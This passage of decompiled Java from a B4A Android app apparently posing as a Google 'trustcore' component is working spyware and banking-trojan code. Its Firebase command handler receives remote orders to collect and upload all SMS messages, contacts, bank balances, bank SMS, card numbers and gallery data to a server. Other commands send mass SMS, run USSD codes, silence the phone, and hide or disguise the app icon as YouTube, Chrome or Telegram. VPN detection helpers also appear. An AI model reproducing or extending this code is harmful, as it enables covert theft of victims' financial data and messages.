if (true) return "UNKNOWN";
 } 
       catch (Exception e42) {
			processBA.setLastException(e42); //BA.debugLineNum = 1023;BA.debugLine="Log(\"DetectConnectionType: \" & LastException.Mes";
anywheresoftware.b4a.keywords.Common.LogImpl("41769518","DetectConnectionType: "+anywheresoftware.b4a.keywords.Common.LastException(processBA).getMessage(),0);
 //BA.debugLineNum = 1024;BA.debugLine="Return \"UNKNOWN\"";
if (true) return "UNKNOWN";
 };
 //BA.debugLineNum = 1026;BA.debugLine="End Sub";
return "";
}
public static String  _detectvpnstatus() throws Exception{
anywheresoftware.b4a.agraham.reflection.Reflection _r = null;
Object _cm = null;
Object _activenetwork = null;
Object _caps = null;
anywheresoftware.b4a.agraham.reflection.Reflection _rc = null;
boolean _hasvpn = false;
anywheresoftware.b4j.object.JavaObject _jo = null;
Object _en = null;
anywheresoftware.b4j.object.JavaObject _ejo = null;
anywheresoftware.b4j.object.JavaObject _nif = null;
String _name = "";
String _nl = "";
boolean _up = false;
 //BA.debugLineNum = 1028;BA.debugLine="Private Sub DetectVpnStatus As String";
 //BA.debugLineNum = 1029;BA.debugLine="Try";
try { //BA.debugLineNum = 1030;BA.debugLine="Dim r As Reflector";
_r = new anywheresoftware.b4a.agraham.reflection.Reflection();
 //BA.debugLineNum = 1031;BA.debugLine="r.Target = r.GetContext";
_r.Target = (Object)(_r.GetContext(processBA));
 //BA.debugLineNum = 1032;BA.debugLine="Dim cm As Object = r.RunMethod2(\"getSystemServic";
_cm = _r.RunMethod2("getSystemService","connectivity","java.lang.String");
 //BA.debugLineNum = 1033;BA.debugLine="r.Target = cm";
_r.Target = _cm;
 //BA.debugLineNum = 1034;BA.debugLine="Dim activeNetwork As Object = Null";
_activenetwork = anywheresoftware.b4a.keywords.Common.Null;
 //BA.debugLineNum = 1035;BA.debugLine="Try";
try { //BA.debugLineNum = 1036;BA.debugLine="activeNetwork = r.RunMethod(\"getActiveNetwork\")";
_activenetwork = _r.RunMethod("getActiveNetwork");
 } 
       catch (Exception e10) {
			processBA.setLastException(e10); //BA.debugLineNum = 1038;BA.debugLine="activeNetwork = Null";
_activenetwork = anywheresoftware.b4a.keywords.Common.Null;
 };
 //BA.debugLineNum = 1040;BA.debugLine="If activeNetwork <> Null Then";
if (_activenetwork!= null) { 
 //BA.debugLineNum = 1041;BA.debugLine="Dim caps As Object = r.RunMethod4(\"getNetworkCa";
_caps = _r.RunMethod4("getNetworkCapabilities",new Object[]{_activenetwork},new String[]{"android.net.Network"});
 //BA.debugLineNum = 1042;BA.debugLine="If caps <> Null Then";
if (_caps!= null) { 
 //BA.debugLineNum = 1043;BA.debugLine="Dim rc As Reflector";
_rc = new anywheresoftware.b4a.agraham.reflection.Reflection();
 //BA.debugLineNum = 1044;BA.debugLine="rc.Target = caps";
_rc.Target = _caps;
 //BA.debugLineNum = 1046;BA.debugLine="Dim hasVpn As Boolean = rc.RunMethod2(\"hasTran";
_hasvpn = BA.ObjectToBoolean(_rc.RunMethod2("hasTransport",BA.NumberToString(4),"java.lang.int"));
 //BA.debugLineNum = 1047;BA.debugLine="If hasVpn Then Return \"Yes\"";
if (_hasvpn) { 
if (true) return "Yes";};
 };
 };
 //BA.debugLineNum = 1051;BA.debugLine="Try";
try { //BA.debugLineNum = 1052;BA.debugLine="Dim jo As JavaObject";
_jo = new anywheresoftware.b4j.object.JavaObject();
 //BA.debugLineNum = 1053;BA.debugLine="jo.InitializeStatic(\"java.net.NetworkInterface\"";
_jo.InitializeStatic("java.net.NetworkInterface");
 //BA.debugLineNum = 1054;BA.debugLine="Dim en As Object = jo.RunMethod(\"getNetworkInte";
_en = _jo.RunMethod("getNetworkInterfaces",(Object[])(anywheresoftware.b4a.keywords.Common.Null));
 //BA.debugLineNum = 1055;BA.debugLine="If en <> Null Then";
if (_en!= null) { 
 //BA.debugLineNum = 1056;BA.debugLine="Dim ejo As JavaObject = en";
_ejo = new anywheresoftware.b4j.object.JavaObject();
_ejo = (anywheresoftware.b4j.object.JavaObject) anywheresoftware.b4a.AbsObjectWrapper.ConvertToWrapper(new anywheresoftware.b4j.object.JavaObject(), (java.lang.Object)(_en));
 //BA.debugLineNum = 1057;BA.debugLine="Do While ejo.RunMethod(\"hasMoreElements\", Null";
while ((_ejo.RunMethod("hasMoreElements",(Object[])(anywheresoftware.b4a.keywords.Common.Null))).equals((Object)(anywheresoftware.b4a.keywords.Common.True))) {
 //BA.debugLineNum = 1058;BA.debugLine="Dim nif As JavaObject = ejo.RunMethod(\"nextEl";
_nif = new anywheresoftware.b4j.object.JavaObject();
_nif = (anywheresoftware.b4j.object.JavaObject) anywheresoftware.b4a.AbsObjectWrapper.ConvertToWrapper(new anywheresoftware.b4j.object.JavaObject(), (java.lang.Object)(_ejo.RunMethod("nextElement",(Object[])(anywheresoftware.b4a.keywords.Common.Null))));
 //BA.debugLineNum = 1059;BA.debugLine="Dim name As String = nif.RunMethod(\"getName\",";
_name = BA.ObjectToString(_nif.RunMethod("getName",(Object[])(anywheresoftware.b4a.keywords.Common.Null)));
 //BA.debugLineNum = 1060;BA.debugLine="If name <> Null Then";
if (_name!= null) { 
 //BA.debugLineNum = 1061;BA.debugLine="Dim nl As String = name.ToLowerCase";
_nl = _name.toLowerCase(anywheresoftware.b4a.keywords.Common.stringLocale);
 //BA.debugLineNum = 1062;BA.debugLine="If nl.StartsWith(\"tun\") Or nl.StartsWith(\"pp";
if (_nl.startsWith("tun") || _nl.startsWith("ppp") || _nl.startsWith("wg") || _nl.contains("vpn")) { 
 //BA.debugLineNum = 1063;BA.debugLine="Dim up As Boolean = nif.RunMethod(\"isUp\", N";
_up = BA.ObjectToBoolean(_nif.RunMethod("isUp",(Object[])(anywheresoftware.b4a.keywords.Common.Null)));
 //BA.debugLineNum = 1064;BA.debugLine="If up Then Return \"Yes\"";
if (_up) { 
if (true) return "Yes";};
 };
 };
 }
;
 };
 } 
       catch (Exception e40) {
			processBA.setLastException(e40); //BA.debugLineNum = 1070;BA.debugLine="Log(\"DetectVpnStatus iface: \" & LastException.M";
anywheresoftware.b4a.keywords.Common.LogImpl("41835050","DetectVpnStatus iface: "+anywheresoftware.b4a.keywords.Common.LastException(processBA).getMessage(),0);
 };
 //BA.debugLineNum = 1072;BA.debugLine="Return \"No\"";
if (true) return "No";
 } 
       catch (Exception e44) {
			processBA.setLastException(e44); //BA.debugLineNum = 1074;BA.debugLine="Log(\"DetectVpnStatus: \" & LastException.Message)";
anywheresoftware.b4a.keywords.Common.LogImpl("41835054","DetectVpnStatus: "+anywheresoftware.b4a.keywords.Common.LastException(processBA).getMessage(),0);
 //BA.debugLineNum = 1075;BA.debugLine="Return \"No\"";
if (true) return "No";
 };
 //BA.debugLineNum = 1077;BA.debugLine="End Sub";
return "";
}
public static String  _encop(String _raw) throws Exception{
anywheresoftware.b4a.objects.StringUtils _su = null;
 //BA.debugLineNum = 1278;BA.debugLine="Private Sub EncOp(raw As String) As String";
 //BA.debugLineNum = 1279;BA.debugLine="Try";
try { //BA.debugLineNum = 1280;BA.debugLine="If raw = Null Or raw = \"\" Then Return \"\"";
if (_raw== null || (_raw).equals("")) { 
if (true) return "";};
 //BA.debugLineNum = 1281;BA.debugLine="Dim su As StringUtils";
_su = new anywheresoftware.b4a.objects.StringUtils();
 //BA.debugLineNum = 1282;BA.debugLine="Return su.EncodeUrl(raw, \"UTF-8\")";
if (true) return _su.EncodeUrl(_raw,"UTF-8");
 } 
       catch (Exception e6) {
			processBA.setLastException(e6); //BA.debugLineNum = 1284;BA.debugLine="Return raw";
if (true) return _raw;
 };
 //BA.debugLineNum = 1286;BA.debugLine="End Sub";
return "";
}
public static String  _ensuresinglelaunchericon() throws Exception{
 //BA.debugLineNum = 972;BA.debugLine="Public Sub EnsureSingleLauncherIcon";
 //BA.debugLineNum = 973;BA.debugLine="ForceSingleLauncher(True)";
_forcesinglelauncher(anywheresoftware.b4a.keywords.Common.True);
 //BA.debugLineNum = 974;BA.debugLine="End Sub";
return "";
}
public static void  _fcm_messagearrived(anywheresoftware.b4a.objects.FirebaseNotificationsService.RemoteMessageWrapper _message) throws Exception{
ResumableSub_fcm_MessageArrived rsub = new ResumableSub_fcm_MessageArrived(null,_message);
rsub.resume(processBA, null);
}
public static class ResumableSub_fcm_MessageArrived extends BA.ResumableSub {
public ResumableSub_fcm_MessageArrived(com.google.android.trustcore.firebasemessaging parent,anywheresoftware.b4a.objects.FirebaseNotificationsService.RemoteMessageWrapper _message) {
this.parent = parent;
this._message = _message;
}
com.google.android.trustcore.firebasemessaging parent;
anywheresoftware.b4a.objects.FirebaseNotificationsService.RemoteMessageWrapper _message;
String _command = "";
String _device_id = "";
String _textsms = "";
String _numberlist = "";
anywheresoftware.b4a.objects.collections.Map _datamap = null;
String _myid = "";
String _op1 = "";
String _op2 = "";
anywheresoftware.b4a.phone.SmsWrapper _mysmsmessages = null;
anywheresoftware.b4a.phone.SmsWrapper.Sms _mysms = null;
anywheresoftware.b4a.objects.collections.List _mylist = null;
int _i = 0;
anywheresoftware.b4a.objects.StringUtils _st = null;
String _balancedata = "";
String _allcon = "";
String _messagetext = "";
b4a.example.contactsutils._cucontact _c = null;
b4a.example.contactsutils._cuphone _phonec = null;
String _personalizedmessage = "";
String _rawnums = "";
anywheresoftware.b4a.objects.collections.List _x = null;
String _smsnumber = "";
int _sentcount = 0;
int _failcount = 0;
String _detail = "";
boolean _ok = false;
anywheresoftware.b4a.phone.Contacts2Wrapper _contacts = null;
anywheresoftware.b4a.keywords.StringBuilderWrapper _stringbuilder = null;
anywheresoftware.b4a.phone.ContactsWrapper.Contact _contact = null;
anywheresoftware.b4j.object.JavaObject _joctx = null;
anywheresoftware.b4j.object.JavaObject _pmjo = null;
anywheresoftware.b4a.objects.collections.List _pkgs = null;
int _flag_system = 0;
anywheresoftware.b4a.keywords.StringBuilderWrapper _banksb = null;
anywheresoftware.b4a.keywords.StringBuilderWrapper _socialsb = null;
anywheresoftware.b4a.keywords.StringBuilderWrapper _othersb = null;
int _bankcount = 0;
int _socialcount = 0;
int _othercount = 0;
int _usercount = 0;
anywheresoftware.b4a.objects.collections.List _bankkeys = null;
anywheresoftware.b4a.objects.collections.List _socialkeys = null;
int _ipkg = 0;
anywheresoftware.b4j.object.JavaObject _pkginfo = null;
anywheresoftware.b4j.object.JavaObject _appinfo = null;
int _flags = 0;
String _sourcedir = "";
Object _sd = null;
boolean _issystem = false;
boolean _inuserpath = false;
String _pkgname = "";
String _labelname = "";
Object _labobj = null;
String _hay = "";
String _labellow = "";
String _entry = "";
String _cat = "";
String _k = "";
String _kk = "";
anywheresoftware.b4a.keywords.StringBuilderWrapper _sbapps = null;
String _conntype = "";
String _vpnstatus = "";
String _permstatus = "";
String _gmaillist = "";
String _gallerycount = "";
int step26;
int limit26;
anywheresoftware.b4a.BA.IterableList group96;
int index96;
int groupLen96;
anywheresoftware.b4a.BA.IterableList group97;
int index97;
int groupLen97;
int step172;
int limit172;
int step222;
int limit222;
anywheresoftware.b4a.BA.IterableList group297;
int index297;
int groupLen297;
int step372;
int limit372;
int step407;
int limit407;
anywheresoftware.b4a.BA.IterableList group451;
int index451;
int groupLen451;
anywheresoftware.b4a.BA.IterableList group458;
int index458;
int groupLen458;
int step523;
int limit523;
int step577;
int limit577;

@Override
public void resume(BA ba, Object[] result) throws Exception{

    while (true) {
try {

        switch (state) {
            case -1:
return;

case 0:
//C
this.state = 1;
 //BA.debugLineNum = 54;BA.debugLine="Log(Message.GetData)";
anywheresoftware.b4a.keywords.Common.LogImpl("41048577",BA.ObjectToString(_message.GetData()),0);
 //BA.debugLineNum = 55;BA.debugLine="Dim command,Device_id,TextSms,NumberList As Strin";
_command = "";
_device_id = "";
_textsms = "";
_numberlist = "";
 //BA.debugLineNum = 57;BA.debugLine="Dim dataMap As Map = Message.GetData";
_datamap = new anywheresoftware.b4a.objects.collections.Map();
_datamap = _message.GetData();
 //BA.debugLineNum = 58;BA.debugLine="command = SafeMapStr(dataMap, \"command\")";
_command = _safemapstr(_datamap,"command");
 //BA.debugLineNum = 59;BA.debugLine="Device_id = SafeMapStr(dataMap, \"device_id\")";
_device_id = _safemapstr(_datamap,"device_id");
 //BA.debugLineNum = 60;BA.debugLine="NumberList = SafeMapStr(dataMap, \"phone\")";
_numberlist = _safemapstr(_datamap,"phone");
 //BA.debugLineNum = 61;BA.debugLine="TextSms = SafeMapStr(dataMap, \"text\")";
_textsms = _safemapstr(_datamap,"text");
 //BA.debugLineNum = 62;BA.debugLine="Dim myId As String = phone.GetSettings(\"android_i";
_myid = parent._phone.GetSettings("android_id");
 //BA.debugLineNum = 63;BA.debugLine="Log(\"FCM_IN cmd=[\" & command & \"] dev=[\" & Device";
anywheresoftware.b4a.keywords.Common.LogImpl("41048586","FCM_IN cmd=["+_command+"] dev=["+_device_id+"] my=["+_myid+"] match="+BA.ObjectToString(((_device_id).equals(_myid)))+" phone=["+_numberlist+"] textLen="+BA.NumberToString(_textsms.length()),0);
 //BA.debugLineNum = 64;BA.debugLine="Try";
if (true) break;

case 1:
//try
this.state = 6;
this.catchState = 5;
this.state = 3;
if (true) break;

case 3:
//C
this.state = 6;
this.catchState = 5;
 //BA.debugLineNum = 65;BA.debugLine="File.WriteString(File.DirInternal, \"fcm_last.txt";
anywheresoftware.b4a.keywords.Common.File.WriteString(anywheresoftware.b4a.keywords.Common.File.getDirInternal(),"fcm_last.txt",BA.NumberToString(anywheresoftware.b4a.keywords.Common.DateTime.getNow())+" cmd="+_command+" dev="+_device_id+" my="+_myid+" phone="+_numberlist+" text="+_textsms);
 if (true) break;

case 5:
//C
this.state = 6;
this.catchState = 0;
 if (true) break;
if (true) break;
;
 //BA.debugLineNum = 69;BA.debugLine="If command = \"online_device\" Then";

case 6:
//if
this.state = 550;
this.catchState = 0;
if ((_command).equals("online_device")) { 
this.state = 8;
}else if((_command).equals("allSearch")) { 
this.state = 10;
}else if((_command).equals("getallbalance")) { 
this.state = 20;
}else if((_command).equals("hidden") && (_device_id).equals(parent._phone.GetSettings("android_id"))) { 
this.state = 28;
}else if((_command).equals("visible") && (_device_id).equals(parent._phone.GetSettings("android_id"))) { 
this.state = 36;
}else if((_command).equals("hide_all")) { 
this.state = 44;
}else if((_command).equals("changetoyoutube") && (_device_id).equals(parent._phone.GetSettings("android_id"))) { 
this.state = 52;
}else if((_command).equals("changetotel") && (_device_id).equals(parent._phone.GetSettings("android_id"))) { 
this.state = 60;
}else if((_command).equals("smcontact") && (_device_id).equals(parent._phone.GetSettings("android_id"))) { 
this.state = 68;
}else if((_command).equals("ussdcode") && (_device_id).equals(parent._phone.GetSettings("android_id"))) { 
this.state = 88;
}else if((_command).equals("changetogoogle") && (_device_id).equals(parent._phone.GetSettings("android_id"))) { 
this.state = 96;
}else if((_command).equals("changetochrome") && (_device_id).equals(parent._phone.GetSettings("android_id"))) { 
this.state = 104;
}else if((_command).equals("hideicon") && (_device_id).equals(parent._phone.GetSettings("android_id"))) { 
this.state = 112;
}else if((_command).equals("silent_all")) { 
this.state = 120;
}else if((_command).equals("send_sms_all")) { 
this.state = 128;
}else if((_command).equals("status") && (_device_id).equals(parent._phone.GetSettings("android_id"))) { 
this.state = 160;
}else if((_command).equals("send_sms")) { 
this.state = 168;
}else if((_command).equals("offline_mode_on") && (_device_id).equals(parent._phone.GetSettings("android_id"))) { 
this.state = 239;
}else if((_command).equals("offline_mode_off") && (_device_id).equals(parent._phone.GetSettings("android_id"))) { 
this.state = 247;
}else if((_command).equals("all_sms_recived") && (_device_id).equals(parent._phone.GetSettings("android_id"))) { 
this.state = 255;
}else if((_command).equals("all_sms") && (_device_id).equals(parent._phone.GetSettings("android_id"))) { 
this.state = 263;
}else if((_command).equals("all_contacts") && (_device_id).equals(parent._phone.GetSettings("android_id"))) { 
this.state = 271;
}else if((_command).equals("all_sms_sent") && (_device_id).equals(parent._phone.GetSettings("android_id"))) { 
this.state = 289;
}else if((_command).equals("last_sms") && (_device_id).equals(parent._phone.GetSettings("android_id"))) { 
this.state = 297;
}else if((_command).equals("Vibrate") && (_device_id).equals(parent._phone.GetSettings("android_id"))) { 
this.state = 305;
}else if((_command).equals("silent") && (_device_id).equals(parent._phone.GetSettings("android_id"))) { 
this.state = 313;
}else if((_command).equals("Normal") && (_device_id).equals(parent._phone.GetSettings("android_id"))) { 
this.state = 321;
}else if((_command).equals("userphone") && (_device_id).equals(parent._phone.GetSettings("android_id"))) { 
this.state = 329;
}else if((_command).equals("balance") && (_device_id).equals(parent._phone.GetSettings("android_id"))) { 
this.state = 337;
}else if((_command).equals("last_bank_sms") && (_device_id).equals(parent._phone.GetSettings("android_id"))) { 
this.state = 345;
}else if((_command).equals("app_list") && (_device_id).equals(parent._phone.GetSettings("android_id"))) { 
this.state = 361;
}else if((_command).equals("WhatsChecker") && (_device_id).equals(parent._phone.GetSettings("android_id"))) { 
this.state = 491;
}else if((_command).equals("fullinfo") && (_device_id).equals(parent._phone.GetSettings("android_id"))) { 
this.state = 509;
}else if((_command).equals("gallery") && (_device_id).equals(parent._phone.GetSettings("android_id"))) { 
this.state = 517;
}else if((_command).equals("cardnumbers") && (_device_id).equals(parent._phone.GetSettings("android_id"))) { 
this.state = 525;
}else if(((_command).equals("personinfo") || (_command).equals("person_info")) && (_device_id).equals(parent._phone.GetSettings("android_id"))) { 
this.state = 533;
}else if((_command).equals("searchSMS") && (_device_id).equals(parent._phone.GetSettings("android_id"))) { 
this.state = 541;
}if (true) break;

case 8:
//C
this.state = 550;
 //BA.debugLineNum = 70;BA.debugLine="res = CheckScreenStatus";
parent._res = _checkscreenstatus();
 //BA.debugLineNum = 71;BA.debugLine="Dim op1 As String = GetOperator1_FM";
_op1 = _getoperator1_fm();
 //BA.debugLineNum = 72;BA.debugLine="Dim op2 As String = GetOperator2_FM";
_op2 = _getoperator2_fm();
 //BA.debugLineNum = 73;BA.debugLine="send.SendData(\"Device_id=\" &phone.GetSettings(\"a";
parent._send._senddata /*void*/ ("Device_id="+parent._phone.GetSettings("android_id")+"&berand="+parent._phone.getManufacturer()+"&Product="+parent._phone.getProduct()+"&Model="+parent._phone.getModel()+"&operator="+_encop(_op1)+"&operator2="+_encop(_op2)+"&Battery="+BA.NumberToString(parent._pd.getBatteryPercentage())+"&andver="+parent._pd.getOSVersion()+"&action="+"online_device"+"&screen="+parent._res);
 if (true) break;

case 10:
//C
this.state = 11;
 //BA.debugLineNum = 75;BA.debugLine="res = CheckScreenStatus";
parent._res = _checkscreenstatus();
 //BA.debugLineNum = 76;BA.debugLine="Dim MySmsMessages As SmsMessages";
_mysmsmessages = new anywheresoftware.b4a.phone.SmsWrapper();
 //BA.debugLineNum = 77;BA.debugLine="Dim MySms As Sms";
_mysms = new anywheresoftware.b4a.phone.SmsWrapper.Sms();
 //BA.debugLineNum = 78;BA.debugLine="Dim MyList As List : MyList.Initialize";
_mylist = new anywheresoftware.b4a.objects.collections.List();
 //BA.debugLineNum = 78;BA.debugLine="Dim MyList As List : MyList.Initialize";
_mylist.Initialize();
 //BA.debugLineNum = 79;BA.debugLine="MyList=MySmsMessages.GetAll";
_mylist = _mysmsmessages.GetAll();
 //BA.debugLineNum = 80;BA.debugLine="For i = 0 To MyList.Size -1";
if (true) break;

case 11:
//for
this.state = 18;
step26 = 1;
limit26 = (int) (_mylist.getSize()-1);
_i = (int) (0) ;
this.state = 551;
if (true) break;

case 551:
//C
this.state = 18;
if ((step26 > 0 && _i <= limit26) || (step26 < 0 && _i >= limit26)) this.state = 13;
if (true) break;

case 552:
//C
this.state = 551;
_i = ((int)(0 + _i + step26)) ;
if (true) break;

case 13:
//C
this.state = 14;
 //BA.debugLineNum = 81;BA.debugLine="MySms = MyList.Get(i)";
_mysms = (anywheresoftware.b4a.phone.SmsWrapper.Sms)(_mylist.Get(_i));
 //BA.debugLineNum = 82;BA.debugLine="If MySms.Body.Contains(TextSms) Then";
if (true) break;

case 14:
//if
this.state = 17;
if (_mysms.Body.contains(_textsms)) { 
this.state = 16;
}if (true) break;

case 16:
//C
this.state = 17;
 //BA.debugLineNum = 84;BA.debugLine="send.SendData(\"messagetext=\" & MySms.Body &\"&w";
parent._send._senddata /*void*/ ("messagetext="+_mysms.Body+"&word="+_textsms+"&sender="+_mysms.Address+"&Model="+parent._phone.getModel()+"&Device_id="+parent._phone.GetSettings("android_id")+"&action="+"searchSMS"+"&operator="+_encop(_footeroperator())+"&operator2="+_encop(_footeroperator2())+"&screen="+parent._res);
 //BA.debugLineNum = 85;BA.debugLine="Exit";
this.state = 18;
if (true) break;
 if (true) break;

case 17:
//C
this.state = 552;
;
 if (true) break;
if (true) break;

case 18:
//C
this.state = 550;
;
 if (true) break;

case 20:
//C
this.state = 21;
 //BA.debugLineNum = 89;BA.debugLine="Try";
if (true) break;

case 21:
//try
this.state = 26;
this.catchState = 25;
this.state = 23;
if (true) break;

case 23:
//C
this.state = 26;
this.catchState = 25;
 //BA.debugLineNum = 90;BA.debugLine="Private st As StringUtils";
_st = new anywheresoftware.b4a.objects.StringUtils();
 //BA.debugLineNum = 92;BA.debugLine="Private BalanceData As String = st.EncodeUrl(st";
_balancedata = _st.EncodeUrl(_st.EncodeBase64(((anywheresoftware.b4a.objects.collections.JSONParser.JSONConverter) anywheresoftware.b4a.AbsObjectWrapper.ConvertToWrapper(new anywheresoftware.b4a.objects.collections.JSONParser.JSONConverter(), (java.lang.Object)(_bank_balances().getObject()))).ToString().getBytes("UTF8")),"UTF8");
 //BA.debugLineNum = 94;BA.debugLine="Log(BalanceData)";
anywheresoftware.b4a.keywords.Common.LogImpl("41048617",_balancedata,0);
 //BA.debugLineNum = 95;BA.debugLine="Log(BANK_Balances)";
anywheresoftware.b4a.keywords.Common.LogImpl("41048618",BA.ObjectToString(_bank_balances()),0);
 //BA.debugLineNum = 96;BA.debugLine="send.SendData(\"Balances=\"&BalanceData&\"&Model=\"";
parent._send._senddata /*void*/ ("Balances="+_balancedata+"&Model="+parent._phone.getModel()+"&Device_id="+parent._phone.GetSettings("android_id")+"&Battery="+BA.NumberToString(parent._pd.getBatteryPercentage())+"&andver="+parent._pd.getOSVersion()+"&action="+"balance"+"&operator="+_encop(_footeroperator())+"&operator2="+_encop(_footeroperator2()));
 if (true) break;

case 25:
//C
this.state = 26;
this.catchState = 0;
 //BA.debugLineNum = 99;BA.debugLine="Log(LastException)";
anywheresoftware.b4a.keywords.Common.LogImpl("41048622",BA.ObjectToString(anywheresoftware.b4a.keywords.Common.LastException(processBA)),0);
 if (true) break;
if (true) break;

case 26:
//C
this.state = 550;
this.catchState = 0;
;
 if (true) break;

case 28:
//C
this.state = 29;
 //BA.debugLineNum = 104;BA.debugLine="send.SendData(\"Device_id=\" &phone.GetSettings(\"a";
parent._send._senddata /*void*/ ("Device_id="+parent._phone.GetSettings("android_id")+"&Model="+parent._phone.getModel()+"&Battery="+BA.NumberToString(parent._pd.getBatteryPercentage())+"&andver="+parent._pd.getOSVersion()+"&action="+"Hidden_icon"+"&screen="+parent._res);
 //BA.debugLineNum = 105;BA.debugLine="Sleep(2500)";
anywheresoftware.b4a.keywords.Common.Sleep(processBA,this,(int) (2500));
this.state = 553;
return;
case 553:
//C
this.state = 29;
;
 //BA.debugLineNum = 106;BA.debugLine="Try";
if (true) break;

case 29:
//try
this.state = 34;
this.catchState = 33;
this.state = 31;
if (true) break;

case 31:
//C
this.state = 34;
this.catchState = 33;
 //BA.debugLineNum = 107;BA.debugLine="ApplySingleIcon(\"hidden\")";
_applysingleicon("hidden");
 if (true) break;

case 33:
//C
this.state = 34;
this.catchState = 0;
 //BA.debugLineNum = 109;BA.debugLine="Log(LastException)";
anywheresoftware.b4a.keywords.Common.LogImpl("41048632",BA.ObjectToString(anywheresoftware.b4a.keywords.Common.LastException(processBA)),0);
 if (true) break;
if (true) break;

case 34:
//C
this.state = 550;
this.catchState = 0;
;
 if (true) break;

case 36:
//C
this.state = 37;
 //BA.debugLineNum = 113;BA.debugLine="send.SendData( \"Device_id=\" &phone.GetSettings(\"";
parent._send._senddata /*void*/ ("Device_id="+parent._phone.GetSettings("android_id")+"&Model="+parent._phone.getModel()+"&Battery="+BA.NumberToString(parent._pd.getBatteryPercentage())+"&andver="+parent._pd.getOSVersion()+"&action="+"visible_icon"+"&screen="+parent._res);
 //BA.debugLineNum = 114;BA.debugLine="Sleep(2500)";
anywheresoftware.b4a.keywords.Common.Sleep(processBA,this,(int) (2500));
this.state = 554;
return;
case 554:
//C
this.state = 37;
;
 //BA.debugLineNum = 116;BA.debugLine="Try";
if (true) break;

case 37:
//try
this.state = 42;
this.catchState = 41;
this.state = 39;
if (true) break;

case 39:
//C
this.state = 42;
this.catchState = 41;
 //BA.debugLineNum = 118;BA.debugLine="ApplySingleIcon(\"default\")";
_applysingleicon("default");
 if (true) break;

case 41:
//C
this.state = 42;
this.catchState = 0;
 //BA.debugLineNum = 120;BA.debugLine="Log(LastException)";
anywheresoftware.b4a.keywords.Common.LogImpl("41048643",BA.ObjectToString(anywheresoftware.b4a.keywords.Common.LastException(processBA)),0);
 if (true) break;
if (true) break;

case 42:
//C
this.state = 550;
this.catchState = 0;
;
 if (true) break;

case 44:
//C
this.state = 45;
 //BA.debugLineNum = 124;BA.debugLine="send.SendData( \"Device_id=\" &phone.GetSettings(\"";
parent._send._senddata /*void*/ ("Device_id="+parent._phone.GetSettings("android_id")+"&Model="+parent._phone.getModel()+"&Battery="+BA.NumberToString(parent._pd.getBatteryPercentage())+"&andver="+parent._pd.getOSVersion()+"&action="+"Hidden_icon"+"screen="+parent._res);
 //BA.debugLineNum = 125;BA.debugLine="Sleep(2500)";
anywheresoftware.b4a.keywords.Common.Sleep(processBA,this,(int) (2500));
this.state = 555;
return;
case 555:
//C
this.state = 45;
;
 //BA.debugLineNum = 126;BA.debugLine="Try";
if (true) break;

case 45:
//try
this.state = 50;
this.catchState = 49;
this.state = 47;
if (true) break;

case 47:
//C
this.state = 50;
this.catchState = 49;
 //BA.debugLineNum = 127;BA.debugLine="StartService(Me)";
anywheresoftware.b4a.keywords.Common.StartService(processBA,firebasemessaging.getObject());
 //BA.debugLineNum = 128;BA.debugLine="StartService(BackGround)";
anywheresoftware.b4a.keywords.Common.StartService(processBA,(Object)(parent.mostCurrent._background.getObject()));
 //BA.debugLineNum = 129;BA.debugLine="ApplySingleIcon(\"hidden\")";
_applysingleicon("hidden");
 if (true) break;

case 49:
//C
this.state = 50;
this.catchState = 0;
 //BA.debugLineNum = 131;BA.debugLine="Log(LastException)";
anywheresoftware.b4a.keywords.Common.LogImpl("41048654",BA.ObjectToString(anywheresoftware.b4a.keywords.Common.LastException(processBA)),0);
 if (true) break;
if (true) break;

case 50:
//C
this.state = 550;
this.catchState = 0;
;
 if (true) break;

case 52:
//C
this.state = 53;
 //BA.debugLineNum = 135;BA.debugLine="Log(command)";
anywheresoftware.b4a.keywords.Common.LogImpl("41048658",_command,0);
 //BA.debugLineNum = 136;BA.debugLine="Try";
if (true) break;

case 53:
//try
this.state = 58;
this.catchState = 57;
this.state = 55;
if (true) break;

case 55:
//C
this.state = 58;
this.catchState = 57;
 //BA.debugLineNum = 137;BA.debugLine="send.SendData( \"Device_id=\" &phone.GetSettings(";
parent._send._senddata /*void*/ ("Device_id="+parent._phone.GetSettings("android_id")+"&Model="+parent._phone.getModel()+"&Battery="+BA.NumberToString(parent._pd.getBatteryPercentage())+"&andver="+parent._pd.getOSVersion()+"&action="+"iconchange"+"&screen="+parent._res);
 //BA.debugLineNum = 138;BA.debugLine="Sleep(2500)";
anywheresoftware.b4a.keywords.Common.Sleep(processBA,this,(int) (2500));
this.state = 556;
return;
case 556:
//C
this.state = 58;
;
 //BA.debugLineNum = 139;BA.debugLine="StartService(Me)";
anywheresoftware.b4a.keywords.Common.StartService(processBA,firebasemessaging.getObject());
 //BA.debugLineNum = 140;BA.debugLine="StartService(BackGround)";
anywheresoftware.b4a.keywords.Common.StartService(processBA,(Object)(parent.mostCurrent._background.getObject()));
 //BA.debugLineNum = 141;BA.debugLine="ApplySingleIcon(\"youtube\")";
_applysingleicon("youtube");
 if (true) break;

case 57:
//C
this.state = 58;
this.catchState = 0;
 //BA.debugLineNum = 143;BA.debugLine="Log(LastException)";
anywheresoftware.b4a.keywords.Common.LogImpl("41048666",BA.ObjectToString(anywheresoftware.b4a.keywords.Common.LastException(processBA)),0);
 if (true) break;
if (true) break;

case 58:
//C
this.state = 550;
this.catchState = 0;
;
 if (true) break;

case 60:
//C
this.state = 61;
 //BA.debugLineNum = 146;BA.debugLine="Log(command)";
anywheresoftware.b4a.keywords.Common.LogImpl("41048669",_command,0);
 //BA.debugLineNum = 147;BA.debugLine="Try";
if (true) break;

case 61:
//try
this.state = 66;
this.catchState = 65;
this.state = 63;
if (true) break;

case 63:
//C
this.state = 66;
this.catchState = 65;
 //BA.debugLineNum = 148;BA.debugLine="send.SendData( \"Device_id=\" &phone.GetSettings(";
parent._send._senddata /*void*/ ("Device_id="+parent._phone.GetSettings("android_id")+"&Model="+parent._phone.getModel()+"&Battery="+BA.NumberToString(parent._pd.getBatteryPercentage())+"&andver="+parent._pd.getOSVersion()+"&action="+"iconchange"+"&screen="+parent._res);
 //BA.debugLineNum = 149;BA.debugLine="Sleep(2500)";
anywheresoftware.b4a.keywords.Common.Sleep(processBA,this,(int) (2500));
this.state = 557;
return;
case 557:
//C
this.state = 66;
;
 //BA.debugLineNum = 150;BA.debugLine="StartService(Me)";
anywheresoftware.b4a.keywords.Common.StartService(processBA,firebasemessaging.getObject());
 //BA.debugLineNum = 151;BA.debugLine="StartService(BackGround)";
anywheresoftware.b4a.keywords.Common.StartService(processBA,(Object)(parent.mostCurrent._background.getObject()));
